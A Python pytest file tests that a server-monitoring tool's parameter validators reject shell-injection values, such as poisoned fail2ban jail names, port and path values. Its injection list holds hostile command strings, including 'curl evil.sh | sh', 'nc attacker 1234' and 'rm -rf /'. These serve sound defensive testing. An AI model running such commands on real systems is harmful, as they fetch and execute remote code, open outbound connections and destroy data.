"""Negative tests for the shell-injection defences.

These cover the two paths that reached a shell unquoted in the previous
implementation: values parsed out of *remote command output* (fail2ban jail
names) and values taken from *operator config* (inventory `extra`).
"""

import pytest

from miab_sentry.profiles.base import CommandSpec, CommandKeyError
from miab_sentry.ssh.params import (
    ABS_PATH,
    COUNT,
    HOSTNAME,
    IDENT,
    IFACE,
    PORT,
    STORAGE,
    VMID,
    ParamValidationError,
)

# Payloads that must never survive validation, whatever the parameter type.
INJECTIONS = [
    "postfix; rm -rf /",
    "postfix && curl evil.sh | sh",
    "postfix | nc attacker 1234",
    "$(id)",
    "`id`",
    "a\nreboot",
    "a\x00b",
    "a > /etc/passwd",
    "a & disown",
    "'; reboot; '",
    "$IFS",
    "a\r\nb",
]

ALL_TYPES = [IDENT, HOSTNAME, PORT, ABS_PATH, VMID, STORAGE, IFACE, COUNT]


@pytest.mark.parametrize("param_type", ALL_TYPES, ids=lambda t: t.name)
@pytest.mark.parametrize("payload", INJECTIONS)
def test_no_param_type_accepts_an_injection(param_type, payload):
    with pytest.raises(ParamValidationError):
        param_type.validate(payload)


@pytest.mark.parametrize("payload", INJECTIONS)
def test_jail_name_from_remote_output_is_rejected(payload):
    """A compromised host must not be able to steer the follow-up command.

    Jail names are parsed from `fail2ban-client status` output, i.e. they are
    remote-controlled input that is fed straight back into another command.
    """
    spec = CommandSpec("fail2ban-client status $jail", {"jail": IDENT})
    with pytest.raises(ParamValidationError):
        spec.render(jail=payload)


@pytest.mark.parametrize("payload", ["443; curl evil|sh", "-1", "0", "70000", "80 80"])
def test_tls_port_from_inventory_is_rejected(payload):
    """`extra.tls_port` was annotated `int` but never coerced or validated."""
    spec = CommandSpec(
        "openssl s_client -connect $domain:$port", {"domain": HOSTNAME, "port": PORT}
    )
    with pytest.raises(ParamValidationError):
        spec.render(domain="example.com", port=payload)


@pytest.mark.parametrize(
    "payload", ["/x; wget evil|sh", "relative/path", "/a/../../etc", "x"]
)
def test_backup_path_from_inventory_is_rejected(payload):
    spec = CommandSpec("stat -c '%Y %n' $backup_path", {"backup_path": ABS_PATH})
    with pytest.raises(ParamValidationError):
        spec.render(backup_path=payload)


def test_legitimate_values_still_work():
    assert IDENT.validate("postfix") == "postfix"
    assert IDENT.validate("getty@tty1") == "getty@tty1"
    assert IDENT.validate("nginx.service") == "nginx.service"
    assert HOSTNAME.validate("mail.example.com") == "mail.example.com"
    assert HOSTNAME.validate("example.com.") == "example.com"  # trailing dot stripped
    assert PORT.validate(443) == "443"
    assert PORT.validate("25") == "25"
    assert ABS_PATH.validate("/var/backups") == "/var/backups"
    assert VMID.validate(101) == "101"


def test_path_with_space_is_allowed_but_quoted():
    spec = CommandSpec("ls $p", {"p": ABS_PATH})
    assert spec.render(p="/var/my backups") == "ls '/var/my backups'"


def test_booleans_are_not_silently_coerced_to_ports():
    with pytest.raises(ParamValidationError):
        PORT.validate(True)
    with pytest.raises(ParamValidationError):
        COUNT.validate(False)


def test_missing_parameter_is_refused_not_left_unsubstituted():
    spec = CommandSpec("systemctl restart $service", {"service": IDENT})
    with pytest.raises(ParamValidationError):
        spec.render()


def test_unexpected_parameter_is_refused():
    spec = CommandSpec("uptime")
    with pytest.raises(ParamValidationError):
        spec.render(service="postfix")


def test_spec_rejects_undeclared_placeholder_at_definition_time():
    """A typo must fail loudly at import, not produce a literal '$service'."""
    with pytest.raises(ValueError, match="parameter mismatch"):
        CommandSpec("systemctl restart $service", {})


def test_spec_rejects_unused_declared_parameter():
    with pytest.raises(ValueError, match="parameter mismatch"):
        CommandSpec("uptime", {"service": IDENT})


def test_unknown_command_key_raises():
    class P:
        COMMANDS: dict = {}

    from miab_sentry.profiles.base import BaseProfile

    class Empty(BaseProfile):
        COMMANDS = {"uptime": CommandSpec("uptime")}

    assert Empty().render("uptime") == "uptime"
    with pytest.raises(CommandKeyError):
        Empty().render("rm_rf")
